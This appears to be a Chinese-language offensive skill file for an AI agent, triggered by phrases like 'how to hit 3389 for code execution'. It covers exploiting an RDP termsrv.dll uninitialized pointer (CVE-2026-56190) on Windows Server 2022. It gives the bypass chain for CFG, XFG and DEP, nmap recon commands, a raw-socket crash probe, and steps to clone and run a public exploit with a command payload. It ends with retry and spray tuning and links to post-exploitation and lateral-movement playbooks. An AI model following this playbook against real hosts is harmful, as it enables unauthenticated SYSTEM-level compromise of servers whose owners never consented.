---
name: windows-rdp-xfg-bypass-rce
aliases: ["远程桌面能直接打出命令吗", "打3389打出代码执行", "termsrv那个洞怎么打", "xfg保护怎么绕过去"]
description: "Use when 打 Windows RDP：termsrv 未初始化指针 + XFG 绕。"
---

# Windows RDP termsrv.dll 未初始化指针 → 绕过 CFG/XFG/DEP 完整 RCE（CVE-2026-56190）

源：`danarhirany300-ctrl/CVE-2026-56190-RCE`。目标 Windows Server 2022 Build 20348.2849 及更早。

## 机制

`termsrv.dll` 的 RDP 通道协商路径里有一处未初始化指针，在特定 PDU 序列下被当作函数指针调用。利用三件套：

1. 堆喷把可控数据落到该指针位置，替代未初始化值
2. 目标进程 `svchost.exe -k termsvcs` 开了 CFG，但该调用点的 CFG bitmap 校验被 XFG（eXtended Flow Guard）的 type-hash 分支绕过——XFG 只比 type hash 不比地址，伪造 hash 相同的跳板即可
3. 跳板落 shellcode 前先 `VirtualProtect` 改页属性，绕 DEP

成果：远程未认证 → `SYSTEM`（termsvcs 服务以 SYSTEM 运行）。

## 前置判定

```bash
# ── 1) RDP 活着 + 拿版本 ──
nmap -Pn -p3389 -sV --script rdp-ntlm-info <target>
#   回包 NetBIOS_Computer_Name / DNS_Computer_Name / Product_Version
#   Build 20348.2849 及更早 = 受影响；20348.2900+ = 已补

# ── 2) NLA 是否开启 ──
nmap -Pn -p3389 --script rdp-enum-encryption <target>
#   "CredSSP (NLA)" = 开；"RDP" + "SSL" = 未开
#   开 NLA 不是死路：PoC 走 NLA 之前的连接序列

# ── 3) 单 PDU 探活（不指望打成，只看崩不崩）──
python3 - <<'PY'
import socket
s = socket.socket(); s.settimeout(5)
s.connect(('<target>', 3389))
s.send(bytes.fromhex('030000130ee000000000000100080003000000'))
print('resp:', s.recv(1024)[:64].hex())
PY
#   正常回 X.224 Connection Confirm；进程崩会超时或 RST
```

## PoC 用法

```bash
git clone --depth 1 https://github.com/danarhirany300-ctrl/CVE-2026-56190-RCE /tmp/xfg
cd /tmp/xfg
pip install -r requirements.txt 2>/dev/null
python3 exploit.py --target <target> --port 3389 --payload 'cmd.exe /c whoami > C:\pwn.txt'
#   成功率与堆布局相关，单次不中就重跑 3-5 次（每次会重连）
```

## 判据

- **成功**：目标 exec 指定命令，落地文件/回连可见；`svchost.exe -k termsvcs` 换新 PID
- **失败但可判**：`dwm.exe` 崩、`termsrv` 服务重启（事件 7031）→ 指针位置对了堆喷没落准，调 `--spray-count`
- **蓝屏**：堆喷撞内核结构 → 降 `--spray-count` 或加 `--safe-mode`

## 边界

- 只对 `Windows Server 2022 Build ≤ 20348.2849` 有效；Win10/11 桌面版 termsrv 偏移不同，PoC 未覆盖
- 目标走 RD Gateway（443）时 3389 不通 → 先打网关或找内网跳板
- 版本判定看 `termsrv.dll` 文件版本（`10.0.20348.2849`）比 Build 号准

## 关联

- 同族内核 RCE：`windows-kernel-rce-pack-2026`
- 拿到 SYSTEM 之后：`post-exp-ops-suite`
- 横向与隧道：`internal-tunnel`
